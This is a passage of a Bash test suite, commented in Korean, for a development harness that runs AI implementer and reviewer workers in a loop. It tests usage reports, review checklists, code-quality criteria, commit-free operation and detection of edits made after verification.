#   같은 응답이 내용 블록마다 겹쳐 적힌 줄은 한 번(현장 기록: 줄 72 · 고유 응답 35), 잘린 줄은 건너뛰고, 응답 없이 죽은 워커도 보인다
test_loop_run_records_worker_usage_from_transcripts() {
  add_feature a "첫째" 'true'
  local bin cfg ev report
  cfg="$(mktemp -d)"
  fake_transcripts "$cfg" sess-1
  # 예산을 작게 두어 a(최대 3,001)가 넘게 한다 — 보고서가 나눌 후보로 알린다(context-budget R5)
  jq '.loop.contextBudget = 3000' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "예산"
  bin="$(fake_loop_claude "$(jq -cn --argjson mu "$(fake_model_usage)" '{type: "result", session_id: "sess-1", result: "끝", total_cost_usd: 0.5, modelUsage: $mu}')")"
  assert_exit 0 env PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" bash "$HARNESS" loop run
  ev="$(jq -c 'select(.event == "loop-usage")' .harness/trace.jsonl)"
  assert_eq "$(jq -c '{available, matches, n: (.workers | length), host: .host.requests}' <<<"$ev")" '{"available":true,"matches":true,"n":3,"host":1}'
  assert_eq "$(jq -c '.workers[0] | {label, role, feature, requests, input, cacheRead, output}' <<<"$ev")" \
    '{"label":"구현:a#1","role":"harness-implementer","feature":"a","requests":2,"input":5202,"cacheRead":5000,"output":50}' "(겹친 줄은 한 번)"
  # 최대 문맥(요청 하나의 입력 최대 — m2: 1 + 0 + 3000)과 기록한 기능(Bash 의 feature record) — 문맥 예산의 재료(context-budget R1)
  assert_eq "$(jq -c '.workers[0] | {peakContext, recorded}' <<<"$ev")" '{"peakContext":3001,"recorded":["a"]}'
  assert_eq "$(jq -c '.host.peakContext' <<<"$ev")" '1102'
  assert_eq "$(jq -c '.workers[1] | {label, requests, input}' <<<"$ev")" '{"label":"선택#1","requests":1,"input":553}' "(잘린 줄은 건너뛴다)"
  assert_eq "$(jq -c '.workers[2] | {label, role, requests}' <<<"$ev")" '{"label":"검증:a#1","role":"harness-reviewer","requests":0}' "(응답 없이 죽은 워커)"
  report="$(cat .harness/runs/report.md)"
  assert_contains "$report" "## 워커별 사용량 — 마지막 실행"
  assert_contains "$report" "결과 JSON 의 모델별 합계와 같다"
  assert_contains "$report" "| harness-implementer | 1 | 2 | 5,202 | 5,000 | 50 |"
  assert_contains "$report" "| 본 세션(워크플로우를 띄움) | 1 | 1 | 1,102 | 1,000 | 10 |"
  assert_contains "$report" "| a | 2 | 2 | 5,202 | 5,000 | 50 |" "(기능별 — 구현 · 검증 워커 둘)"
  assert_contains "$report" "| 구현:a#1 | harness-implementer | claude-opus-5-5 | 2 | 5,202 | 5,000 | 50 |"
  assert_eq "$(jq -c '.contextBudget' <<<"$ev")" '3000' "(그때의 예산을 함께 남긴다)"
  assert_contains "$report" "### 문맥 예산(3K)을 넘은 기능 — 나눌 후보"
  assert_contains "$report" "- a: 최대 3K"
}

# 기록 형식이 바뀌어 합계가 결과 JSON 과 어긋나면 보고서 머리와 하네스 이상 신호에 그대로 적는다(표는 기록 기준)
test_worker_usage_reports_mismatch_with_result_totals() {
  add_feature a "첫째" 'true'
  local bin cfg report
  cfg="$(mktemp -d)"
  fake_transcripts "$cfg" sess-2
  bin="$(fake_loop_claude "$(jq -cn --argjson mu "$(fake_model_usage 61)" '{type: "result", session_id: "sess-2", result: "끝", modelUsage: $mu}')")"
  assert_exit 0 env PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" bash "$HARNESS" loop run
  assert_eq "$(jq -c 'select(.event == "loop-usage") | {matches, mismatch}' .harness/trace.jsonl)" \
    '{"matches":false,"mismatch":[{"model":"claude-opus-5-5","field":"outputTokens","transcript":60,"result":61}]}'
  report="$(cat .harness/runs/report.md)"
  assert_contains "$report" "**대화 기록의 합계가 결과 JSON 과 다르다** — claude-opus-5-5 outputTokens 기록 60 · 결과 61"
  assert_contains "$report" "워커별 사용량: 대화 기록의 합계가 결과 JSON 과 달랐다"
}

# 기록을 찾지 못하면 까닭을 남기고 루프는 그대로 끝난다. 그 뒤 대화 세션에서 돈 실행(loop-end 만 있다)은
#   앞 실행의 값을 이번 것처럼 보이지 않는다
test_worker_usage_unavailable_and_later_session_runs() {
  add_feature a "첫째" 'true'
  local bin cfg
  cfg="$(mktemp -d)"
  bin="$(fake_loop_claude '{"type":"result","session_id":"no-such-session","result":"끝"}')"
  assert_exit 0 env PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" bash "$HARNESS" loop run
  assert_eq "$(jq -r 'select(.event == "loop-usage") | .available' .harness/trace.jsonl)" "false"
  assert_contains "$(cat .harness/runs/report.md)" "읽지 못했다: 대화 기록을 찾지 못했다"
  echo '{"ts":"2099-01-01T00:00:00Z","event":"loop-end","result":"all-done"}' >> .harness/trace.jsonl
  h trace report >/dev/null 2>&1
  assert_contains "$(cat .harness/runs/report.md)" "마지막 실행은 loop run 밖(대화 세션)에서 돌아"
}

# loop run 은 역할별 모델을 워크플로우 인자로도 넘긴다 — 사전 점검을 돌리는 첫 실행기부터 haiku(현장 기록에서 그것만 opus 였다)
test_loop_run_passes_models_to_workflow() {
  add_feature a "첫째" 'true'
  local bin
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  assert_exit 0 env PATH="$bin:$PATH" bash "$HARNESS" loop run
  assert_contains "$(cat "$bin/prompt")" '"models":{"runner":"haiku"}'
}

test_loop_run_refuses_second_run_while_locked() {
  add_feature a "첫째" 'true'
  sleep 30 & local holder=$!
  echo "$holder" > .harness/loop.lock
  local bin
  bin="$(fake_loop_claude done)"
  assert_exit 4 env PATH="$bin:$PATH" bash "$HARNESS" loop run
  kill "$holder" 2>/dev/null; wait "$holder" 2>/dev/null
  assert_exit 0 env PATH="$bin:$PATH" bash "$HARNESS" loop run
}

test_loop_schedule_prints_cron_line_only() {
  local out
  out="$(h loop schedule '*/30 * * * *')"
  assert_contains "$out" "*/30 * * * * cd "
  assert_contains "$out" "loop run >>"
  assert_eq "$(git status --porcelain)" ""
}

# ── 백엔드 코드 기준 ────────────────────────────────────────────────
use_spring() { jq '.preset = "spring"' .harness/project.json > p && mv p .harness/project.json; }

# java_class <경로> <public 메서드 수> [import 줄]
java_class() {
  local path="$1" count="$2" import_line="${3:-}" i
  mkdir -p "$(dirname "$path")"
  {
    echo "package com.shop.order.domain;"
    [[ -n "$import_line" ]] && echo "$import_line"
    echo "public class Order {"
    echo "    public Order() {}"
    echo "    public record Line(long qty) {}"
    for ((i = 1; i <= count; i++)); do echo "    public long amount$i(final long base) { return base; }"; done
    echo "    private void hidden() {}"
    echo "}"
  } > "$path"
}

test_check_warns_on_too_many_public_methods() {
  use_spring
  java_class src/main/java/com/shop/order/domain/Order.java 8
  assert_contains "$(h check src/main/java/com/shop/order/domain/Order.java)" "[methods]"
  assert_contains "$(h check src/main/java/com/shop/order/domain/Order.java)" "public 메서드 8개 > 7"
  java_class src/main/java/com/shop/order/domain/Order.java 7
  assert_eq "$(h check src/main/java/com/shop/order/domain/Order.java | grep -c '\[methods\]' || true)" "0" "(생성자·record 선언은 세지 않는다)"
}

test_check_warns_on_domain_importing_outer_layer() {
  use_spring
  java_class src/main/java/com/shop/order/domain/Order.java 1 "import com.shop.order.infrastructure.JpaOrderRepository;"
  local out
  out="$(h check src/main/java/com/shop/order/domain/Order.java)"
  assert_contains "$out" "[import:domain-outer-layer]"
  assert_exit 0 h check src/main/java/com/shop/order/domain/Order.java
  java_class src/main/java/com/shop/order/domain/Order.java 1 "import com.shop.order.domain.OrderRepository;"
  assert_eq "$(h check src/main/java/com/shop/order/domain/Order.java | grep -c 'import:' || true)" "0"
}

test_check_forbidden_import_can_block() {
  use_spring
  jq '.rules = {forbiddenImports: [{id: "no-infra", files: "*/domain/*.java",
        pattern: "^import[[:space:]]+([A-Za-z0-9_]+\\.)+infrastructure\\.", message: "의존성 방향", severity: "block"}]}' \
    .harness/project.json > p && mv p .harness/project.json
  java_class src/main/java/com/shop/order/domain/Order.java 1 "import com.shop.order.infrastructure.JpaOrderRepository;"
  assert_exit 1 h check src/main/java/com/shop/order/domain/Order.java
}

test_review_criteria_for_spring_include_code_and_design() {
  use_spring
  local out
  out="$(h review --criteria)"
  assert_contains "$out" "K6. 컬렉션에 규칙이 붙으면 일급 컬렉션으로"
  assert_contains "$out" "K8. 디자인 패턴은 조건이 맞을 때만"
  assert_contains "$out" "K9. 설정은 타입 있는 객체로 한곳에서"
  assert_contains "$out" "B2. 의존성 방향을 지킨다"
}

test_review_criteria_always_include_common_code_criteria() {
  local out
  out="$(h review --criteria)"
  assert_contains "$out" "Q1. 정석으로 해결한다 — 땜빵 금지"
  assert_contains "$out" "Q2. 상태 기계는 상태 기계로 만든다"
  assert_contains "$out" "Q3. 동시성 전략은 하나"
  assert_contains "$out" "Q8. 이름이 의도를 드러낸다"
  assert_contains "$out" "삼항 연산자는 잘 쓰지 않는다"
  assert_eq "$(grep -c 'K6\.' <<<"$out" || true)" "0" "(generic 에는 객체지향 기준이 없다)"
}

test_android_gets_oop_criteria_but_not_spring_ones() {
  jq '.preset = "android"' .harness/project.json > p && mv p .harness/project.json
  local out
  out="$(h review --criteria)"
  assert_contains "$out" "K4. 객체에 일을 시킨다"
  assert_contains "$out" "(Kotlin) \`@JvmInline value class\`"
  assert_contains "$out" "(Java) Java 21 이면" "(언어를 고르지 않는 프리셋은 언어별 줄을 거르지 않는다)"
  assert_contains "$out" "A1. 화면 상태는 하나의 불변 상태로 흐른다"
  assert_eq "$(grep -c 'K9\.' <<<"$out" || true)" "0" "(Spring 설정 기준은 Android 에 없다)"
}

test_review_context_carries_code_criteria() {
  use_spring
  add_feature a "첫째" 'true'
  assert_contains "$(h review --context a)" "K4. 객체에 일을 시킨다"
}

# ── 커밋 없이 운용 (loop.autoCommit: false) ─────────────────────────
use_ledger_mode() {
  jq '.loop = ((.loop // {}) + {autoCommit: false})' .harness/project.json > p && mv p .harness/project.json
}

# 커밋을 모두 없앤다(파일은 스테이징된 채로). 보고된 상황: 커밋 0개 저장소
drop_all_commits() { git update-ref -d "$(git symbolic-ref HEAD)"; }

commit_count() { git rev-list --all 2>/dev/null | wc -l | tr -d ' '; }

test_ledger_mode_records_without_any_commit() {
  use_ledger_mode
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  drop_all_commits
  assert_exit 0 h feature preflight "(커밋 0개·더러운 트리라도 기준선으로 시작)"
  assert_eq "$(test -s .harness/baseline.json && echo saved)" "saved"
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  verify_and_review sub
  assert_exit 0 h feature record sub
  assert_eq "$(status_of sub)" "passing"
  assert_eq "$(commit_count)" "0" "(커밋을 만들지 않는다)"
  assert_eq "$(git for-each-ref refs/heads refs/harness | wc -l | tr -d ' ')" "0" "(브랜치도 만들지 않는다)"
  assert_eq "$(h baseline show | grep -c 'src/math.js' || true)" "0" "(기록 뒤 기준선이 갱신된다)"
}

test_ledger_mode_review_context_sees_staged_files_without_head() {
  use_ledger_mode
  add_feature a "첫째" 'true'
  drop_all_commits
  h feature preflight >/dev/null 2>&1
  echo 'export const div = (a, b) => a / b;' > src/div.js
  git add src/div.js
  local out
  out="$(h review --context a)"
  assert_contains "$out" "- src/div.js"
  assert_contains "$out" "+export const div"
}

test_ledger_mode_test_guard_compares_with_baseline() {
  use_ledger_mode
  drop_all_commits
  assert_contains "$(h test-guard)" "감시하지 못했다" "(기준선이 없으면 조용히 통과하지 않는다)"
  h baseline save >/dev/null
  delete_lines 'add(0, 0)' tests/math.test.js
  assert_exit 1 h test-guard
  assert_contains "$(h test-guard --json)" '"weakened":true'
}

test_ledger_mode_blocked_feature_is_set_aside_as_patch() {
  use_ledger_mode
  add_feature mul "곱하기" 'grep -q "const mul =" src/math.js'
  h feature preflight >/dev/null 2>&1
  echo 'export const mull = 1;' >> src/math.js
  h feature verify mul >/dev/null 2>&1 || true
  h feature verify mul >/dev/null 2>&1 || true
  assert_eq "$(status_of mul)" "blocked"
  assert_eq "$(parked_ref_of mul)" ".harness/parked/mul.patch"
  assert_contains "$(cat .harness/parked/mul.patch)" "+export const mull = 1;"
  assert_eq "$(grep -c mull src/math.js || true)" "0" "(작업 트리는 기준선으로 되돌아간다)"
  assert_eq "$(commit_count)" "2"
}

test_ledger_mode_risky_feature_waits_and_approve_brings_it_back() {
  use_ledger_mode
  add_feature pay "결제" 'test -f src/payment.js'
  h feature preflight >/dev/null 2>&1
  echo 'export const pay = () => true;' > src/payment.js
  verify_and_review pay
  assert_exit 0 h feature record pay
  assert_eq "$(status_of pay)" "awaiting-approval"
  assert_eq "$(test -e src/payment.js && echo left || echo set-aside)" "set-aside"
  assert_exit 0 h feature approve pay
  assert_eq "$(status_of pay)" "passing"
  assert_eq "$(test -f src/payment.js && echo back)" "back"
  assert_eq "$(test -e .harness/parked/pay.patch && echo left || echo dropped)" "dropped"
  assert_eq "$(commit_count)" "2" "(승인도 커밋하지 않는다)"
}

test_ledger_mode_claimed_scopes_keep_features_apart() {
  use_ledger_mode
  add_feature a "에이" 'test -f src/a.js'
  add_feature b "비" 'test -f src/b.js'
  h feature preflight >/dev/null 2>&1
  echo 'export const a = 1;' > src/a.js
  echo 'export const b = 1;' > src/b.js
  h feature claim a --files src/a.js >/dev/null
  h feature claim b --files src/b.js >/dev/null
  assert_eq "$(h review --context a | grep -c 'src/b.js' || true)" "0" "(a 의 검증에는 b 가 보이지 않는다)"
  verify_and_review a
  h feature record a >/dev/null 2>&1
  assert_eq "$(status_of a)" "passing"
  assert_contains "$(h review --context b)" "- src/b.js" "(a 를 기록해도 b 의 변경은 기준선에 섞이지 않는다)"
  assert_eq "$(jq -c '.features[] | select(.id == "a") | .scope' .harness/features.json)" "null" "(기록하면 범위를 지운다)"
}

test_adopt_is_refused_in_ledger_mode() {
  use_ledger_mode
  add_feature a "에이" 'true'
  assert_exit 2 h feature adopt a harness/wip-a
}

test_feature_commit_is_an_alias_of_record() {
  add_feature sub "빼기" 'true'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  verify_and_review sub
  assert_exit 0 h feature commit sub
  assert_eq "$(status_of sub)" "passing"
}

test_review_reject_requires_reason_and_records_failure() {
  add_feature sub "빼기" 'true'
  h feature verify sub >/dev/null 2>&1
  assert_exit 2 h feature review sub --reject
  assert_exit 0 h feature review sub --reject --reason "플래그로 흉내 낸 상태 기계"
  assert_eq "$(status_of sub)" "pending"
  assert_eq "$(field_of sub lastFailure)" "리뷰 반려: 플래그로 흉내 낸 상태 기계"
}

# ── 검증 대조표 ─────────────────────────────────────────────────────
# full_checklist [위반ID] → 대조표 항목 전부를 채운 JSON (위반ID 하나는 violated)
full_checklist() {
  h review --context "$1" | sed -n '/^## 대조표 항목/,/^$/p' | sed -n 's/^- \([A-Z][A-Z0-9]*\): .*/\1/p' \
    | jq -Rsc --arg bad "${2:-}" 'split("\n") | map(select(length > 0))
        | {checks: map(if . == $bad then {id: ., result: "violated", where: "src/math.js:2", note: "플래그로 흉내 낸 상태"}
                       else {id: ., result: "kept", where: "", note: "확인함"} end),
           summary: "요약"}'
}

# 붙인 뒤 이 기준이 든 검증이 10번 모두 해당 없음이면 빼라고 제안한다. 뺀 번호는 다시 쓰지 않는다.
test_report_suggests_removing_project_criterion_that_never_applies() {
  local report=.harness/runs/report.md line i
  add_feature sub "빼기" 'true'
  h criteria add --title "금액은 Money 로" --rule "금액을 숫자로 들고 다니지 않는다" >/dev/null
  h feature verify sub >/dev/null 2>&1
  h feature review sub --verdict-json "$(full_checklist sub | jq -c '.checks |= map(if .id == "P1" then .result = "na" else . end)')" >/dev/null
  line="$(tail -n 1 .harness/trace.jsonl)"
  assert_eq "$(jq -c '[(.na | index("P1") != null), (.kept | index("Q2") != null), .violated]' <<<"$line")" '[true,true,[]]'
  for i in 1 2 3 4 5 6 7 8; do echo "$line" >> .harness/trace.jsonl; done
  h trace report >/dev/null 2>&1
  assert_not_contains "$(cat $report)" "## 프로젝트 기준 정리" "(9번은 아직 이르다)"
  echo "$line" >> .harness/trace.jsonl
  h trace report >/dev/null 2>&1
  assert_contains "$(cat $report)" "**P1** 금액은 Money 로 — 붙인 뒤 이 기준이 든 검증 10번 모두 해당 없음"
  assert_contains "$(cat $report)" "harness criteria remove P1 --why '<뺀 이유>'"

  assert_exit 2 h criteria remove Q2
  assert_exit 2 h criteria remove P7
  h criteria add --title "로그에 토큰 금지" --rule "토큰을 로그로 남기지 않는다" >/dev/null
  assert_exit 2 h criteria remove P1   # sub 는 검증을 마쳐 reviewed(진행 중) — 루프 안에서는 빼지 못한다
  h feature record sub >/dev/null 2>&1
  h criteria remove P1 --why "결제 모듈이 없어졌다" >/dev/null
  assert_not_contains "$(cat .harness/criteria/project.md)" "Money"
  assert_contains "$(cat .harness/criteria/project.md)" "## P2. 로그에 토큰 금지"
  assert_eq "$(jq -r 'select(.event == "criteria-remove") | .why' .harness/trace.jsonl)" "결제 모듈이 없어졌다"
  assert_eq "$(cat .harness/criteria/removed.txt)" "P1	금액은 Money 로	결제 모듈이 없어졌다" "(프롬프트에 들어가지 않는 파일에 남긴다)"
  h criteria remove P2 >/dev/null
  h criteria add --title "새 규칙" --rule "규칙" >/dev/null
  assert_contains "$(h criteria list)" "P3    새 규칙" "(뺀 번호 P1 · P2 는 다시 쓰지 않는다)"
  h trace report >/dev/null 2>&1
  assert_not_contains "$(cat $report)" "## 프로젝트 기준 정리" "(뺀 기준은 다시 제안하지 않는다)"
}

test_review_checklist_all_kept_approves() {
  add_feature sub "빼기" 'true'
  h feature verify sub >/dev/null 2>&1
  assert_exit 0 h feature review sub --verdict-json "$(full_checklist sub)"
  assert_eq "$(status_of sub)" "reviewed"
  assert_eq "$(jq -r '.features[0].lastReview.checks | length' .harness/features.json)" "11" "(REQ·REG·Q1~Q9 대조표가 원장에 남는다)"
}

test_review_checklist_violation_rejects_with_location() {
  add_feature sub "빼기" 'true'
  h feature verify sub >/dev/null 2>&1
  h feature review sub --verdict-json "$(full_checklist sub Q2)" >/dev/null
  assert_eq "$(status_of sub)" "pending"
  assert_eq "$(field_of sub lastFailure)" "리뷰 반려: Q2 src/math.js:2 — 플래그로 흉내 낸 상태"
}

test_review_checklist_with_missing_items_rejects() {
  add_feature sub "빼기" 'true'
  h feature verify sub >/dev/null 2>&1
  h feature review sub --verdict-json '{"checks":[{"id":"REQ","result":"kept"},{"id":"REG","result":"kept"}],"summary":"승인"}' >/dev/null
  assert_eq "$(status_of sub)" "pending" "(대조표를 건너뛰면 승인하지 않는다)"
  assert_contains "$(field_of sub lastFailure)" "검증 대조표에 빠진 항목: Q1, Q2"
}

test_review_checklist_bad_shape_rejects() {
  add_feature sub "빼기" 'true'
  h feature verify sub >/dev/null 2>&1
  h feature review sub --verdict-json '{"approved": true}' >/dev/null
  assert_contains "$(field_of sub lastFailure)" "검증 대조표 형식이 틀렸다"
}

test_review_checklist_from_file() {
  add_feature sub "빼기" 'true'
  h feature verify sub >/dev/null 2>&1
  mkdir -p .harness/verdicts
  full_checklist sub > .harness/verdicts/sub.json   # 검증 프롬프트가 알려 주는 자리 (비교 대상 밖)
  assert_exit 0 h feature review sub --verdict-file .harness/verdicts/sub.json
  assert_eq "$(status_of sub)" "reviewed"
  assert_eq "$(test -e .harness/verdicts/sub.json && echo left || echo removed)" "removed" \
    "(판정과 대조표는 원장에 남았다 — 파일이 남으면 커밋 운용에서 트리가 깨끗하지 않다)"
  assert_eq "$(jq -r '.features[0].lastReview.summary' .harness/features.json)" "요약"
}

# 루프와 사람이 같은 자리(.harness/verdicts/<id>.json)를 쓴다. 게이트를 통과하면 앞 시도의 대조표를 지워,
# 이번 검증자가 쓰지 않았을 때 낡은 판정이 제출되지 않게 한다.
test_verify_clears_stale_verdict_and_missing_file_is_an_error() {
  add_feature sub "빼기" 'true'
  mkdir -p .harness/verdicts
  echo '{"checks":[],"summary":"앞 시도"}' > .harness/verdicts/sub.json
  h feature verify sub >/dev/null 2>&1
  assert_eq "$(test -e .harness/verdicts/sub.json && echo left || echo removed)" "removed"
  assert_exit 2 h feature review sub --verdict-file .harness/verdicts/sub.json
  assert_contains "$(h feature review sub --verdict-file .harness/verdicts/sub.json 2>&1)" "대조표 파일이 없다"
  assert_eq "$(status_of sub)" "verified" "(제출되지 않았다)"
  assert_contains "$(h prompt review sub --mode loop)" "대조표 JSON 을 .harness/verdicts/sub.json 에 저장한다"
  assert_not_contains "$(h prompt review sub --mode loop)" "--verdict-file"
}

# ── 프로젝트 기준 ───────────────────────────────────────────────────
test_project_criteria_join_checklist_and_prompts() {
  add_feature sub "빼기" 'true'
  h criteria add --title "같은 정보를 두 번 담지 않는다" --rule "한 값은 한 필드에만" >/dev/null
  h criteria add --title "버튼 차단은 공용 처리 하나로" --rule "화면마다 다르게 막지 않는다" >/dev/null
  assert_contains "$(h criteria list)" "P2    버튼 차단은 공용 처리 하나로"
  assert_contains "$(h review --context sub)" "- P1: 같은 정보를 두 번 담지 않는다"
  assert_contains "$(h prompt implement sub)" "## P2. 버튼 차단은 공용 처리 하나로"
  assert_contains "$(h review --criteria)" "## P1. 같은 정보를 두 번 담지 않는다"
}

test_criteria_add_requires_title_and_rule() {
  assert_exit 2 h criteria add --title "제목만"
}

test_criteria_show_prints_only_selected_items() {
  local out
  out="$(h criteria show Q3)"
  assert_contains "$out" "## Q3. 동시성 전략은 하나"
  assert_eq "$(grep -c '^## ' <<<"$out")" "1" "(그 항목만)"
  assert_eq "$(h criteria show Q1 Q3 | grep -c '^## ')" "2"
  assert_contains "$(h criteria show Z9 2>&1)" "검증 기준에 없다: Z9"
  assert_contains "$(h criteria show)" "## Q1."
}

# ── 표준 프롬프트 ───────────────────────────────────────────────────
test_prompt_implement_carries_everything_useful() {
  h feature add --id cache --desc "캐싱" --acceptance false --design docs/design/c.md \
    --decisions-json '[{"question":"D1 저장소","answer":"Redis"}]' >/dev/null
  git add -A && git commit -qm "add cache"
  h feature verify cache >/dev/null 2>&1 || true
  local out
  out="$(h prompt implement cache)"
  assert_contains "$out" "설계 문서: docs/design/c.md"
  assert_contains "$out" "- D1 저장소 → Redis"
  assert_contains "$out" "[직전 시도 실패"
  assert_contains "$out" "## Q3. 동시성 전략은 하나"
  assert_eq "$(h feature brief cache)" "$out" "(brief 는 prompt implement 와 같다)"
}

test_prompt_review_is_self_contained() {
  add_feature sub "빼기" 'true'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  local out
  out="$(h prompt review sub)"
  assert_contains "$out" "독립 검증자"
  assert_contains "$out" "feature review sub --verdict-file"
  assert_contains "$out" "## 대조표 항목"
  assert_contains "$out" "+export const sub"
}

# ── 검증 후 변경 (drift) ────────────────────────────────────────────
pass_feature() {  # pass_feature <id> — 게이트·검증·기록까지
  verify_and_review "$1"
  h feature record "$1" >/dev/null 2>&1
}

test_drift_catches_edit_after_verification() {
  use_ledger_mode
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  h feature preflight >/dev/null 2>&1
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  pass_feature sub
  assert_eq "$(jq -r '.features[0].verifiedFiles | keys | join(",")' .harness/features.json)" "src/math.js"
  assert_contains "$(h feature drift)" "검증 후 바뀐 기능 없음"
  echo '// 상태바 손질' >> src/math.js
  assert_contains "$(h feature drift)" "- sub: src/math.js"
  h feature preflight >/dev/null 2>&1
  assert_eq "$(status_of sub)" "pending" "(다음 루프가 다시 검증하도록 대기열로)"
  assert_eq "$(field_of sub lastFailure)" "검증 후 변경됨: src/math.js"
}

test_drift_skips_shared_record_files() {
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  jq '.rules.driftIgnore = ["docs/*"]' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "공용 문서는 감시하지 않는다"
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  mkdir -p docs/refactoring && echo '- sub 완료' > docs/refactoring/README.md
  pass_feature sub
  assert_eq "$(status_of sub)" "passing"
  assert_eq "$(jq -r '.features[0].verifiedFiles | keys | join(",")' .harness/features.json)" "src/math.js" "(공용 문서는 검증 파일로 남기지 않는다)"
  assert_contains "$(git show --name-only --format= HEAD)" "docs/refactoring/README.md" "(기능 커밋에는 담긴다)"
  echo '- 목차 정리' >> docs/refactoring/README.md && git commit -qam "사람이 목차를 고침"
  assert_contains "$(h feature drift)" "검증 후 바뀐 기능 없음"
  echo '// 손으로 고친 코드' >> src/math.js
  assert_contains "$(h feature drift)" "- sub: src/math.js" "(코드는 그대로 감시한다)"
}

# 통과한 기능 여럿이 함께 가진 문서(공용 기록)가 바뀌면 사전 점검이 다시 열지 않고 묻는다 — ADR 두 줄에 통과 기능 5개가 다시 열렸다(현장 보고 O10)
test_preflight_asks_before_reopening_for_shared_record() {
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  add_feature mul "곱하기" 'grep -q "const mul" src/math.js'
  mkdir -p docs
  echo 'export const sub = (a, b) => a - b;' >> src/math.js; echo '- ADR-1 빼기' >> docs/DECISIONS.md
  pass_feature sub
  echo 'export const mul = (a, b) => a * b;' >> src/math.js; echo '- ADR-2 곱하기' >> docs/DECISIONS.md
  pass_feature mul
  assert_eq "$(status_of sub),$(status_of mul)" "passing,passing"
  echo '- ADR-3 사람이 덧붙임' >> docs/DECISIONS.md && git commit -qam "ADR 덧붙임"
  local out
  out="$(h feature preflight --json)"
  assert_eq "$(jq -r .ok <<<"$out")" "false"
  assert_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "검증 뒤 바뀐 문서를 통과한 기능 여럿이 함께 가졌다: docs/DECISIONS.md(sub, mul)"
  assert_eq "$(status_of sub),$(status_of mul)" "passing,passing" "(묻기 전에는 다시 열지 않는다)"
  jq '.rules.driftIgnore = ["docs/DECISIONS.md"]' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "공용 기록"
  assert_eq "$(h feature preflight --json | jq -r .ok)" "true"
  assert_eq "$(status_of sub),$(status_of mul)" "passing,passing"
  echo '// 손으로 고친 코드' >> src/math.js && git commit -qam "코드"
  h feature preflight >/dev/null 2>&1
  assert_eq "$(status_of sub),$(status_of mul)" "pending,pending" "(코드는 그대로 다시 연다)"
}

test_drift_ignore_also_covers_hashes_recorded_before_the_setting() {
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  mkdir -p docs && echo '- sub' > docs/index.md
  pass_feature sub
  echo '- 정리' >> docs/index.md && git commit -qam "목차"
  assert_contains "$(h feature drift)" "- sub: docs/index.md"
  jq '.rules.driftIgnore = ["docs/index.md"]' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  assert_contains "$(h feature drift)" "검증 후 바뀐 기능 없음" "(설정을 나중에 더해도 다시 열지 않는다)"
}

test_drift_ignores_changes_verified_by_a_later_feature() {
  use_ledger_mode
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  add_feature mul "곱하기" 'grep -q "const mul" src/math.js'
  h feature preflight >/dev/null 2>&1
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  pass_feature sub
  echo 'export const mul = (a, b) => a * b;' >> src/math.js
  pass_feature mul
  assert_contains "$(h feature drift)" "검증 후 바뀐 기능 없음" "(mul 이 같은 파일을 고쳤지만 그 변경은 검증됐다)"
}

# 다른 기능이 정당하게 지운 파일 — 그 파일을 검증했던 통과 기능은 다시 열리지 않는다(현장 보고 V)
test_drift_absorbs_file_deleted_by_a_later_feature() {
  use_ledger_mode
  add_feature x "엑스" 'true'
  add_feature y "와이" 'true'
  h feature preflight >/dev/null 2>&1
  echo 'export const a = 1;' > src/a.js
  echo 'export const x = 1;' > src/x.js
  h feature start x >/dev/null; h feature claim x --files src/a.js,src/x.js >/dev/null
  pass_feature x
  assert_eq "$(jq -r '.features[0].verifiedFiles | keys | join(",")' .harness/features.json)" "src/a.js,src/x.js"
  h feature start y >/dev/null
  rm src/a.js
  echo 'export const y = 1;' > src/y.js
  h feature claim y --files src/a.js,src/y.js
  pass_feature y
  assert_eq "$(status_of y)" "passing"
  assert_contains "$(h feature drift)" "검증 후 바뀐 기능 없음" "(y 가 지운 파일은 검증된 변경이다)"
}

# 검증하며 띄운 도구가 바꾼 추적 파일 · 만든 파일은 판정을 제출할 때 검증자가 일을 시작한 때(prompt review)로 되돌린다
#   (현장 보고 V2 — next dev 가 tsconfig.json 을 고쳤다. 처음에는 게이트 때와 비교해 다른 기능이 기록한 파일까지 치웠다 — 트러블슈팅 T7)
test_review_undoes_side_effects_of_tools_the_reviewer_ran() {
  use_ledger_mode
  add_feature x "엑스" 'true'
  add_feature y "와이" 'true'
  echo '{"include":["src"]}' > tsconfig.json && git add -A && git commit -qm "tsconfig"
  h feature preflight >/dev/null 2>&1
  h feature start x >/dev/null; echo 'export const x = 1;' > src/x.js; h feature claim x --files src/x.js >/dev/null
  h feature verify x >/dev/null 2>&1
  h prompt review x --mode loop >/dev/null   # 검증자가 일을 시작한다 — 그때의 트리를 남긴다
  assert_eq "$(grep -cE '^[0-9a-f]{40}$' .harness/runs/review-start/x)" "1"
  echo '{"include":["src",".next-check/types/**/*.ts"]}' > tsconfig.json   # 검증자가 띄운 dev 서버의 부작용
  mkdir -p .next-check && echo built > .next-check/out.txt
  # 대조표 파일이 없는 제출은 사용 오류다 — 되돌리기 기록을 쓰지 않아 다시 낼 때 되돌린다(예전에는 여기서 기록을 써 버렸다)
  assert_exit 2 h feature review x --verdict-file .harness/verdicts/x.json
  assert_eq "$(test -e .harness/runs/review-start/x && echo kept || echo used)" "kept"
  local out
  out="$(h feature review x --approve 2>&1)"
  assert_contains "$out" "검증 중 바뀐 파일 2개를 검증자가 일을 시작한 때로 되돌렸다"
  assert_eq "$(cat tsconfig.json)" '{"include":["src"]}'
